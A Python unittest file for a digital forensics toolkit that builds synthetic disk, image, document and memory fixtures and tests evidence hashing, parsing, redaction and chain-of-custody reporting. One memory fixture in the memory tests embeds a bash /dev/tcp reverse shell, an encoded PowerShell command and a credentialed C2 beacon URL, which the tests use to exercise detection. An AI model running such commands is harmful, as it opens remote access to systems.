"""Digital Forensics Intelligence Lab tests with generated fixtures only."""

from contextlib import closing
import hashlib
import json
import os
from pathlib import Path
import sqlite3
import struct
import tempfile
import threading
import unittest
from unittest import mock
import uuid
import zipfile
import zlib

from networkluki_cyberlab import forensic_lab as lab
from networkluki_cyberlab.storage import Store


def gpt_image(corrupt_header: bool = False) -> bytes:
    image = bytearray(4 * 1024 * 1024)
    image[446 + 4] = 0xEE
    struct.pack_into("<II", image, 446 + 8, 1, len(image) // 512 - 1)
    image[510:512] = b"\x55\xaa"
    entry = bytearray(128)
    entry[0:16] = uuid.UUID("0fc63daf-8483-4772-8e79-3d69d8477de4").bytes_le
    entry[16:32] = uuid.UUID("11111111-2222-3333-4444-555555555555").bytes_le
    struct.pack_into("<QQQ", entry, 32, 2048, 4095, 0)
    name = "root|fs".encode("utf-16-le")
    entry[56:56 + len(name)] = name
    table = bytes(entry) + bytes(128 * 127)
    image[1024:1024 + len(table)] = table
    header = bytearray(92)
    header[0:8] = b"EFI PART"
    struct.pack_into("<IIII", header, 8, 0x10000, 92, 0, 0)
    struct.pack_into("<QQQQ", header, 24, 1, len(image) // 512 - 1, 34, len(image) // 512 - 34)
    header[56:72] = uuid.UUID("aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee").bytes_le
    struct.pack_into("<QII", header, 72, 2, 128, 128)
    struct.pack_into("<I", header, 88, zlib.crc32(table))
    struct.pack_into("<I", header, 16, zlib.crc32(bytes(header)) ^ (1 if corrupt_header else 0))
    image[512:604] = header
    superblock = 2048 * 512 + 1024
    struct.pack_into("<H", image, superblock + 56, 0xEF53)
    struct.pack_into("<I", image, superblock + 96, 0x40)
    struct.pack_into("<I", image, superblock + 44, 1_700_000_000)
    struct.pack_into("<I", image, superblock + 48, 1_700_000_100)
    image[superblock + 120:superblock + 126] = b"rootfs"
    return bytes(image)


def mbr_image() -> bytes:
    image = bytearray(2 * 1024 * 1024)
    image[510:512] = b"\x55\xaa"
    # Primary FAT32 at LBA 64 and an extended partition at LBA 1024.
    image[446] = 0x80
    image[446 + 4] = 0x0C
    struct.pack_into("<II", image, 446 + 8, 64, 512)
    image[462 + 4] = 0x0F
    struct.pack_into("<II", image, 462 + 8, 1024, 2048)
    fat = 64 * 512
    image[fat + 3:fat + 11] = b"MSDOS5.0"
    image[fat + 71:fat + 82] = b"EVIDENCE   "
    image[fat + 82:fat + 90] = b"FAT32   "
    # First EBR: logical Linux partition at 1024+16, linking to a second EBR at +512.
    ebr = 1024 * 512
    image[ebr + 510:ebr + 512] = b"\x55\xaa"
    image[ebr + 446 + 4] = 0x83
    struct.pack_into("<II", image, ebr + 446 + 8, 16, 100)
    image[ebr + 462 + 4] = 0x05
    struct.pack_into("<II", image, ebr + 462 + 8, 512, 600)
    second = (1024 + 512) * 512
    image[second + 510:second + 512] = b"\x55\xaa"
    image[second + 446 + 4] = 0x82
    struct.pack_into("<II", image, second + 446 + 8, 16, 50)
    # Link the second EBR back to the first to prove the walk is loop-safe.
    image[second + 462 + 4] = 0x05
    struct.pack_into("<II", image, second + 462 + 8, 0, 600)
    return bytes(image)


def jpeg_with_exif() -> bytes:
    entries = []
    data = bytearray()
    base = 8

    def ascii_entry(tag, text):
        raw = text.encode() + b"\x00"
        entries.append((tag, 2, len(raw), raw))

    ascii_entry(0x010F, "ExampleCam")
    ascii_entry(0x0110, "Model\nX")
    entries.append((0x8825, 4, 1, None))
    ifd_size = 2 + 12 * len(entries) + 4
    data_offset = base + ifd_size
    blobs = bytearray()
    encoded = bytearray(struct.pack("<H", len(entries)))
    gps_offset_position = None
    for tag, kind, count, raw in entries:
        if raw is None:
            gps_offset_position = len(encoded) + 8
            encoded += struct.pack("<HHII", tag, kind, count, 0)
        elif len(raw) <= 4:
            encoded += struct.pack("<HHI", tag, kind, count) + raw.ljust(4, b"\x00")
        else:
            encoded += struct.pack("<HHII", tag, kind, count, data_offset + len(blobs))
            blobs += raw
    encoded += b"\x00\x00\x00\x00"
    gps_ifd = base + len(encoded) + len(blobs)
    struct.pack_into("<I", encoded, gps_offset_position, gps_ifd)
    gps_entries = 4
    rationals_offset = gps_ifd + 2 + 12 * gps_entries + 4
    gps = bytearray(struct.pack("<H", gps_entries))
    gps += struct.pack("<HHI", 1, 2, 2) + b"N\x00\x00\x00"
    gps += struct.pack("<HHII", 2, 5, 3, rationals_offset)
    gps += struct.pack("<HHI", 3, 2, 2) + b"W\x00\x00\x00"
    gps += struct.pack("<HHII", 4, 5, 3, rationals_offset + 24)
    gps += b"\x00\x00\x00\x00"
    gps += struct.pack("<6I", 59, 1, 19, 1, 3000, 100) + struct.pack("<6I", 18, 1, 4, 1, 0, 1)
    tiff = b"II*\x00" + struct.pack("<I", 8) + bytes(encoded) + bytes(blobs) + bytes(gps)
    segment = b"Exif\x00\x00" + tiff
    data += b"\xff\xd8" + b"\xff\xe1" + struct.pack(">H", len(segment) + 2) + segment
    data += b"\xff\xfe" + struct.pack(">H", 2 + 7) + b"comment" + b"\xff\xda\x00\x02" + b"\x00" * 16 + b"\xff\xd9"
    return bytes(data)


def png_with_text() -> bytes:
    def chunk(kind, body):
        return struct.pack(">I", len(body)) + kind + body + struct.pack(">I", zlib.crc32(kind + body))
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", bytes(13)) + chunk(b"tEXt", b"Author\x00Alice")
            + chunk(b"zTXt", b"Comment\x00\x00" + zlib.compress(b"compressed note"))
            + chunk(b"tIME", struct.pack(">HBBBBB", 2024, 5, 6, 7, 8, 9)) + chunk(b"IEND", b""))


class EvidenceTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name)

    def tearDown(self):
        self.temporary.cleanup()

    def test_baseline_and_verification_do_not_modify_evidence(self):
        path = self.root / "evidence.bin"
        content = b"\x7fELF" + os.urandom(3 * 1024 * 1024)
        path.write_bytes(content)
        before = path.stat().st_mtime_ns
        baseline = lab.acquire_evidence(str(path))
        self.assertEqual(baseline["sha256"], hashlib.sha256(content).hexdigest())
        self.assertEqual(baseline["bytes_hashed"], len(content))
        verified = lab.verify_evidence(str(path), "  " + baseline["sha256"].upper() + "\n")
        self.assertEqual(verified["outcome"], "match")
        self.assertEqual(path.read_bytes(), content)
        self.assertEqual(path.stat().st_mtime_ns, before)

    def test_mismatch_is_reported(self):
        path = self.root / "evidence.bin"
        path.write_bytes(b"original")
        result = lab.verify_evidence(str(path), hashlib.sha256(b"tampered").hexdigest())
        self.assertEqual(result["outcome"], "mismatch")
        self.assertIn("MISMATCH", result["interpretation"])

    def test_rejects_invalid_expected_hash_and_inputs(self):
        path = self.root / "evidence.bin"
        path.write_bytes(b"x")
        for value in ("", "abc", "g" * 64, None, "a" * 65):
            with self.subTest(value=value), self.assertRaises(ValueError):
                lab.verify_evidence(str(path), value)
        with self.assertRaises(ValueError):
            lab.acquire_evidence(str(self.root))
        link = self.root / "link.bin"
        try:
            link.symlink_to(path)
        except (OSError, NotImplementedError):
            self.skipTest("Symbolic links unavailable")
        with self.assertRaises(ValueError):
            lab.acquire_evidence(str(link))

    def test_cancellation(self):
        path = self.root / "evidence.bin"
        path.write_bytes(b"x" * 1024)
        cancel = threading.Event()
        cancel.set()
        with self.assertRaisesRegex(RuntimeError, "cancelled"):
            lab.acquire_evidence(str(path), cancel)


class DiskImageTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name)

    def tearDown(self):
        self.temporary.cleanup()

    def write(self, data: bytes, name="disk.img") -> str:
        path = self.root / name
        path.write_bytes(data)
        return str(path)

    def test_gpt_partition_and_ext4_superblock(self):
        result = lab.analyze_disk_image(self.write(gpt_image()))
        self.assertEqual(result["partition_scheme"], "GPT")
        self.assertTrue(result["gpt"]["valid"])
        partition = result["partitions"][0]
        self.assertEqual(partition["type"], "Linux filesystem")
        self.assertEqual(partition["unique_guid"], "11111111-2222-3333-4444-555555555555")
        self.assertEqual(partition["start_offset"], 2048 * 512)
        self.assertFalse(partition["beyond_image_end"])
        filesystem = result["filesystems"][0]
        self.assertEqual(filesystem["filesystem"], "ext4")
        self.assertEqual(filesystem["volume_label"], "rootfs")
        self.assertEqual(filesystem["last_write_utc"], "2023-11-14T22:15:00+00:00")

    def test_gpt_crc_mismatch_is_reported(self):
        result = lab.analyze_disk_image(self.write(gpt_image(corrupt_header=True)))
        self.assertFalse(result["gpt"]["valid"])
        self.assertIn("GPT header CRC32 does not match.", result["gpt"]["problems"])

    def test_mbr_with_loop_safe_extended_chain(self):
        result = lab.analyze_disk_image(self.write(mbr_image()))
        self.assertEqual(result["partition_scheme"], "MBR")
        types = [partition["type"] for partition in result["partitions"]]
        self.assertEqual(types, ["FAT32 (LBA)", "Extended (LBA)", "Linux", "Linux swap / Solaris"])
        self.assertTrue(result["partitions"][0]["bootable"])
        self.assertEqual(result["partitions"][2]["first_lba"], 1024 + 16)
        self.assertEqual(result["partitions"][3]["first_lba"], 1024 + 512 + 16)
        fat = result["filesystems"][0]
        self.assertEqual((fat["filesystem"], fat["volume_label"]), ("FAT32", "EVIDENCE"))
        self.assertNotIn("Extended", " ".join(item["location"] for item in result["filesystems"]))

    def test_unpartitioned_ntfs_volume_and_containers(self):
        volume = bytearray(4096)
        volume[3:11] = b"NTFS    "
        struct.pack_into("<HB", volume, 11, 512, 8)
        struct.pack_into("<QQ", volume, 40, 7, 4)
        struct.pack_into("<Q", volume, 72, 0xABCDEF)
        volume[510:512] = b"\x55\xaa"
        result = lab.analyze_disk_image(self.write(bytes(volume)))
        self.assertEqual(result["partition_scheme"], "none detected")
        self.assertEqual(result["filesystems"][0]["filesystem"], "NTFS")
        self.assertEqual(result["filesystems"][0]["cluster_bytes"], 4096)
        container = lab.analyze_disk_image(self.write(b"EVF\x09\x0d\x0a\xff\x00" + bytes(1000), "image.E01"))
        self.assertEqual(container["image_format"], "EnCase E01 (EWF)")
        self.assertEqual(container["partitions"], [])
        self.assertIn("convert", container["note"].lower())


class MemoryTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name)

    def tearDown(self):
        self.temporary.cleanup()

    def test_indicators_are_redacted_and_keys_not_copied(self):
        key_body = b"MIIEsecretkeymaterialXYZ"
        data = (b"\x00" * 64 + b"https://user:Pa55word@c2.example:8443/beacon?id=Qsecret9#fragXYZ\x00"
                + "http://wide.example/path".encode("utf-16-le") + b"\x00 192.168.1.10 8.8.8.8 1.2.3.999 "
                + b"Admin@Example.COM -----BEGIN OPENSSH PRIVATE KEY-----\n" + key_body
                + b"\npowershell.exe -NoP -enc SQBFAFgA bash -i >& /dev/tcp/10.0.0.1/4444 ")
        path = self.root / "memory.raw"
        path.write_bytes(data)
        result = lab.analyze_memory_image(str(path))
        urls = [item["value"] for item in result["indicators"]["urls"]["items"]]
        self.assertIn("https://[credentials redacted]@c2.example:8443/beacon?[query redacted]", urls)
        self.assertIn("http://wide.example/path", urls)
        addresses = {item["value"]: item["scope"] for item in result["indicators"]["ipv4"]["items"]}
        self.assertEqual(addresses["192.168.1.10"], "private")
        self.assertEqual(addresses["8.8.8.8"], "public")
        self.assertNotIn("1.2.3.999", addresses)
        self.assertEqual(result["indicators"]["emails"]["items"][0]["value"], "admin@example.com")
        signals = {item["signal"] for item in result["review_signals"]}
        self.assertEqual(signals, {"powershell_encoded_command", "bash_dev_tcp"})
        self.assertEqual(result["private_key_markers"]["offsets"], [data.index(b"-----BEGIN")])
        encoded = json.dumps(result)
        for secret in ("Qsecret9", "Pa55word", "fragXYZ", "user:", key_body.decode()):
            self.assertNotIn(secret, encoded)

    def test_chunk_boundaries_count_each_occurrence_once(self):
        unit = b"--- http://edge.example/abcdef 10.20.30.40 ---"
        data = unit * 300
        path = self.root / "memory.raw"
        path.write_bytes(data)
        with mock.patch.object(lab, "CHUNK_BYTES", 37):
            result = lab.analyze_memory_image(str(path))
        self.assertEqual(result["indicators"]["urls"]["items"][0]["count"], 300)
        self.assertEqual(result["indicators"]["ipv4"]["items"][0]["count"], 300)

    def test_lime_and_elf_core_formats(self):
        ranges = b""
        for start, payload in ((0x1000, b"A" * 16), (0x9000, b"B" * 8)):
            ranges += b"EMiL" + struct.pack("<IQQQ", 1, start, start + len(payload) - 1, 0) + payload
        path = self.root / "lime.mem"
        path.write_bytes(ranges)
        image = lab.analyze_memory_image(str(path))["image"]
        self.assertEqual((image["format"], image["range_count"], image["physical_bytes_described"], image["valid"]),
                         ("LiME", 2, 24, True))
        header = bytearray(64)
        header[0:6] = b"\x7fELF\x02\x01"
        struct.pack_into("<H", header, 16, 4)
        struct.pack_into("<Q", header, 32, 64)
        struct.pack_into("<HH", header, 54, 56, 3)
        table = struct.pack("<I", 4) + bytes(52) + struct.pack("<I", 1) + bytes(52) + struct.pack("<I", 1) + bytes(52)
        path = self.root / "core"
        path.write_bytes(bytes(header) + table)
        image = lab.analyze_memory_image(str(path))["image"]
        self.assertEqual((image["format"], image["pt_load_segments"], image["pt_note_segments"]),
                         ("ELF core dump", 2, 1))


class MetadataTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name)

    def tearDown(self):
        self.temporary.cleanup()

    def write(self, name, data):
        path = self.root / name
        path.write_bytes(data)
        return path

    def test_jpeg_exif_gps_and_escaped_text(self):
        data = jpeg_with_exif()
        path = self.write("photo.jpg", data)
        result = lab.extract_metadata(str(path))
        embedded = result["embedded_metadata"]
        self.assertEqual(result["sha256"], hashlib.sha256(data).hexdigest())
        self.assertEqual(embedded["camera_make"], "ExampleCam")
        self.assertEqual(embedded["camera_model"], "Model\\u000aX")
        self.assertAlmostEqual(embedded["gps"]["latitude"], 59.325, places=4)
        self.assertAlmostEqual(embedded["gps"]["longitude"], -18.066667, places=4)
        self.assertEqual(embedded["comment"], "comment")
        self.assertEqual(path.read_bytes(), data)

    def test_png_text_and_time(self):
        result = lab.extract_metadata(str(self.write("image.png", png_with_text())))
        embedded = result["embedded_metadata"]
        self.assertEqual(embedded["png_modified_utc"], "2024-05-06T07:08:09+00:00")
        self.assertIn({"key": "Author", "value": "Alice"}, embedded["text_chunks"])
        self.assertIn({"key": "Comment", "value": "compressed note"}, embedded["text_chunks"])

    def test_pdf_info_and_risk_names(self):
        pdf = (b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /Names << /JavaScript 3 0 R >> >> endobj\n"
               b"4 0 obj << /Author (Jane \\(J\\) Doe) /Producer <FEFF00540065007300740020004F00630074> "
               b"/CreationDate (D:20240102100000+01'00') >> endobj\ntrailer << /Info 4 0 R >>\n%%EOF")
        result = lab.extract_metadata(str(self.write("doc.pdf", pdf)))
        embedded = result["embedded_metadata"]
        self.assertEqual(embedded["pdf_info"]["author"], "Jane (J) Doe")
        self.assertEqual(embedded["pdf_info"]["producer"], "Test Oct")
        self.assertEqual(embedded["pdf_signals"], {"OpenAction": 1, "JavaScript": 1})

    def test_office_properties_macro_signal_and_dtd_rejection(self):
        path = self.root / "report.docm"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("[Content_Types].xml", "<Types/>")
            archive.writestr("docProps/core.xml",
                             '<cp:coreProperties xmlns:cp="urn:cp" xmlns:dc="http://purl.org/dc/elements/1.1/" '
                             'xmlns:dcterms="http://purl.org/dc/terms/"><dc:creator>Eve</dc:creator>'
                             '<dcterms:created>2024-03-01T08:00:00Z</dcterms:created></cp:coreProperties>')
            archive.writestr("docProps/app.xml", '<!DOCTYPE x [<!ENTITY a "aaaa">]><Properties>&a;</Properties>')
            archive.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0")
        result = lab.extract_metadata(str(path))
        embedded = result["embedded_metadata"]
        self.assertEqual(embedded["core_properties"]["creator"], "Eve")
        self.assertIn("_rejected", embedded["app_properties"])
        self.assertTrue(embedded["document_signals"]["vba_macro_project"])

    def test_malformed_inputs_do_not_raise(self):
        for name, data in (("bad.jpg", b"\xff\xd8\xff\xe1\x00\x10Exif\x00\x00MM\x00*\xff\xff\xff\xff"),
                           ("bad.png", b"\x89PNG\r\n\x1a\n\xff\xff\xff\xffIHDR"),
                           ("bad.zip", b"PK\x03\x04" + bytes(40)),
                           ("bad.pdf", b"%PDF-1.4 /Author <zz /Title (unterminated")):
            with self.subTest(name=name):
                result = lab.extract_metadata(str(self.write(name, data)))
                self.assertEqual(result["sha256"], hashlib.sha256(data).hexdigest())


class TimelineTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name) / "evidence"
        self.root.mkdir()

    def tearDown(self):
        self.temporary.cleanup()

    def test_macb_rows_are_sorted_and_links_skipped(self):
        early = self.root / "early.txt"
        late = self.root / "sub" / "late.txt"
        late.parent.mkdir()
        early.write_text("a")
        late.write_text("b")
        os.utime(early, ns=(1_600_000_000 * 10**9, 1_600_000_000 * 10**9))
        os.utime(late, ns=(1_700_000_000 * 10**9, 1_650_000_000 * 10**9))
        try:
            (self.root / "link").symlink_to(early)
        except (OSError, NotImplementedError):
            pass
        result = lab.build_timeline(str(self.root))
        rows = result["timeline"]
        self.assertEqual(rows, sorted(rows, key=lambda row: (row["time"], row["path"])))
        self.assertEqual(rows[0]["path"], "early.txt")
        self.assertEqual(rows[0]["macb"][:2], "MA")
        late_rows = {row["macb"][:2]: row["time"] for row in rows if row["path"] == "sub/late.txt"}
        # os.utime takes (atime, mtime).
        self.assertEqual(late_rows[".A"], "2023-11-14T22:13:20+00:00")
        self.assertEqual(late_rows["M."], "2022-04-15T05:20:00+00:00")
        self.assertNotIn("link", {row["path"] for row in rows})
        if (self.root / "link").is_symlink():
            self.assertEqual(result["skipped"]["links_or_junctions"], 1)

    def test_control_characters_in_names_are_escaped_and_limit_applies(self):
        if os.name != "posix":
            self.skipTest("POSIX file names")
        (self.root / "bad\nname").write_text("x")
        with mock.patch.object(lab, "MAX_TIMELINE_ENTRIES", 1):
            (self.root / "other").write_text("y")
            result = lab.build_timeline(str(self.root))
        self.assertTrue(result["truncated"])
        full = lab.build_timeline(str(self.root))
        self.assertIn("bad\\u000aname", {row["path"] for row in full["timeline"]})

    def test_rejects_files_and_links(self):
        target = self.root / "file"
        target.write_text("x")
        with self.assertRaises(ValueError):
            lab.build_timeline(str(target))
        link = self.root.parent / "dirlink"
        try:
            link.symlink_to(self.root, target_is_directory=True)
        except (OSError, NotImplementedError):
            self.skipTest("Symbolic links unavailable")
        with self.assertRaises(ValueError):
            lab.build_timeline(str(link))


class CustodyAndReportTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.root = Path(self.temporary.name)
        self.store = Store(self.root / "data")

    def tearDown(self):
        self.temporary.cleanup()

    def test_chain_detects_edits_and_deletions(self):
        record = self.store.add_result("Case", "evidence", {"operation": "acquisition", "sha256": "a" * 64})
        first = self.store.add_custody_event("Case", "acquired", "Analyst", "disk.img", "a" * 64, "baseline", record)
        second = self.store.add_custody_event("Case", "transferred", "Analyst", "disk.img", note="to lab safe")
        self.store.add_custody_event("Case", "note", "Analyst", "disk.img", note="sealed")
        self.assertEqual(second["previous_hash"], first["entry_hash"])
        chain = self.store.verify_custody_chain("Case")
        self.assertTrue(chain["valid"])
        self.assertEqual(chain["events"], 3)
        # closing() is required: sqlite3's own context manager commits but leaves the file open,
        # which Windows then refuses to delete during temporary-directory cleanup.
        with closing(sqlite3.connect(self.store.path)) as connection, connection:
            connection.execute("UPDATE custody_events SET note = 'edited' WHERE sequence = 2")
        chain = self.store.verify_custody_chain("Case")
        self.assertFalse(chain["valid"])
        self.assertTrue(any("content does not match" in problem for problem in chain["problems"]))
        # closing() is required: sqlite3's own context manager commits but leaves the file open,
        # which Windows then refuses to delete during temporary-directory cleanup.
        with closing(sqlite3.connect(self.store.path)) as connection, connection:
            connection.execute("DELETE FROM custody_events WHERE sequence = 2")
        problems = " ".join(self.store.verify_custody_chain("Case")["problems"])
        self.assertIn("Sequence gap", problems)
        self.assertIn("does not link", problems)
        self.assertTrue(self.store.verify_custody_chain("Other")["valid"])

    def test_custody_validation(self):
        other = self.store.add_result("Other", "evidence", {"x": 1})
        for kwargs in ({"action": "deleted"}, {"examiner": ""}, {"evidence": "bad\x00"},
                       {"evidence_sha256": "A" * 64}, {"note": "line\nbreak"}, {"record_id": other},
                       {"record_id": True}):
            arguments = {"project": "Case", "action": "note", "examiner": "Analyst", "evidence": "item", **kwargs}
            with self.subTest(kwargs=kwargs), self.assertRaises(ValueError):
                self.store.add_custody_event(**arguments)
        self.assertEqual(self.store.list_custody_events("Case"), [])

    def test_report_register_mismatch_timeline_and_escaping(self):
        digest = "b" * 64
        baseline = self.store.add_result("Case", "evidence", {"operation": "acquisition", "sha256": digest,
                                                              "name": "disk|image.raw", "size_bytes": 10,
                                                              "acquired_at": "2024-01-01T00:00:00+00:00"})
        self.store.add_result("Case", "evidence", {"operation": "verification", "sha256": "c" * 64,
                                                   "expected_sha256": digest, "outcome": "mismatch",
                                                   "name": "disk|image.raw", "verified_at": "2024-01-02T00:00:00+00:00"})
        self.store.add_result("Case", "metadata", {"operation": "metadata", "name": "photo.jpg", "sha256": "d" * 64,
                                                   "embedded_metadata": {"date_time_original": "2023:12:31 23:59:00"},
                                                   "source_path": "/case/photo.jpg"})
        self.store.add_custody_event("Case", "acquired", "Analyst", "disk|image.raw", digest, "baseline", baseline)
        records = self.store.list_results("Case")
        custody = self.store.list_custody_events("Case")
        chain = self.store.verify_custody_chain("Case")
        report = lab.case_report("Case", "Analyst", records, custody, chain)
        self.assertIn(f"`{digest}`", report)
        self.assertIn("disk\\|image.raw", report)
        self.assertIn("WARNING: at least one verification did not match", report)
        self.assertIn("2023-12-31T23:59:00 *", report)
        self.assertIn(chain["head_hash"], report)
        self.assertLess(report.index("2023-12-31T23:59:00"), report.index("2024-01-01T00:00:00"))
        brief = lab.hypothesis_brief("Case", records, custody, chain)
        self.assertIn("mismatch", brief)
        destination = self.root / "report.md"
        self.store.export_text_report(report, destination)
        self.assertEqual(destination.read_text(encoding="utf-8"), report)
        with self.assertRaises(ValueError):
            self.store.export_text_report(report, self.root / "data" / "report.md")

    def test_brief_respects_ai_limit(self):
        rows = [{"time": f"2024-01-01T00:00:{index % 60:02d}+00:00", "macb": "M...", "path": "x" * 400,
                 "kind": "file", "size_bytes": 1} for index in range(400)]
        records = [{"id": 1, "module": "timeline", "result": {"timeline": rows, "busiest_days": []}}]
        brief = lab.hypothesis_brief("Case", records, [], {"valid": True, "events": 0})
        self.assertLessEqual(len(brief.encode("utf-8")), lab.MAX_BRIEF_BYTES)

    def test_exif_offset_makes_timezone_known(self):
        records = [{"id": 3, "module": "metadata", "result": {"name": "photo.jpg", "embedded_metadata": {
            "date_time_original": "2024:06:01 12:34:56", "offset_time_original": "+02:00",
            "date_time_digitized": "2024:06:01 12:34:56"}}}]
        events = lab.consolidated_timeline(records, [])
        known = {event["description"].split()[-1]: (event["time"], event["timezone_known"]) for event in events}
        self.assertEqual(known["date_time_original"], ("2024-06-01T10:34:56+00:00", True))
        self.assertEqual(known["date_time_digitized"], ("2024-06-01T12:34:56", False))

    def test_time_normalization(self):
        self.assertEqual(lab._normalize_time("D:20240102100000+01'00'"), ("2024-01-02T09:00:00+00:00", True))
        self.assertEqual(lab._normalize_time("2024:01:02 03:04:05"), ("2024-01-02T03:04:05", False))
        self.assertEqual(lab._normalize_time("2024-03-01T08:00:00Z"), ("2024-03-01T08:00:00+00:00", True))
        self.assertIsNone(lab._normalize_time(""))


if __name__ == "__main__":
    unittest.main()
